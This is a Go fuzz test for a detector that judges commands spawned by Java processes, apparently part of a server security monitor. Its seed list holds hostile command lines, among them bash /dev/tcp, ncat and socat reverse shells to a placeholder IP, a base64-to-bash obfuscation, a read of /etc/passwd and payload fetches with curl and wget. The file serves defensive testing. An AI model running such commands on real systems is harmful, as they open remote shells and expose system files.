package checks

import (
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/alert"
)

// The verdict lexes a command line the attacker writes. It must stay total,
// never escalate without saying why, and never judge a program the exec
// prefilter would not queue.
func FuzzJavaChildVerdict(f *testing.F) {
	for _, seed := range []struct{ program, cmdline string }{
		{"/bin/sh", "sh\x00-c\x00id\x00"},
		{"/bin/bash", "bash\x00-c\x00bash -i >& /dev/tcp/192.0.2.10/4444 0>&1\x00"},
		{"/bin/bash", "bash\x00-c\x00{echo,aGVsbG8=}|{base64,-d}|{bash,-i}\x00"},
		{"/bin/sh", "sh\x00-c\x00cat${IFS}/etc/passwd\x00"},
		{"/bin/sh", "sh\x00-c\x00cu''rl http://192.0.2.10/x\x00"},
		{"/bin/sh", "sh\x00-c\x00npm run build && rsync -e 'ssh -p 2222' -az dist/ deploy@198.51.100.4:/srv/app\x00"},
		{"/bin/sh", "sh\x00-c\x00a >| b |& c $(d) `e` &> f 2>&1 <&- {g,h}x\x00"},
		{"/usr/bin/ncat", "ncat\x00192.0.2.10\x004444\x00-e\x00/bin/sh\x00"},
		{"/usr/bin/socat", "socat\x00tcp:192.0.2.10:4444\x00exec:bash\x00"},
		{"/bin/busybox", "busybox\x00sh\x00-c\x00wget http://192.0.2.10/x\x00"},
		{"/bin/busybox", "busybox\x00"},
		{"/usr/bin/git", "git\x00fetch\x00"},
		{"/bin/sh", ""},
	} {
		f.Add(seed.program, []byte(seed.cmdline))
	}
	f.Fuzz(func(t *testing.T, program string, cmdline []byte) {
		v, ok := javaChildVerdict(program, cmdline)
		if !ok {
			return
		}
		if !IsJavaChildCandidate(program) {
			t.Fatalf("verdict %+v for %q, which the prefilter never queues", v, program)
		}
		switch v.severity {
		case alert.High:
			if v.reason == "" {
				t.Fatalf("High verdict without a reason: %+v", v)
			}
			family, isTool := strings.CutPrefix(v.class, "tool:")
			if v.class != "payload" && (!isTool || family == "") {
				t.Fatalf("High verdict in class %q", v.class)
			}
		case alert.Warning:
			if v.class != "shell" || v.reason != "" {
				t.Fatalf("Warning verdict %+v", v)
			}
		default:
			t.Fatalf("verdict severity %s", v.severity)
		}
	})
}
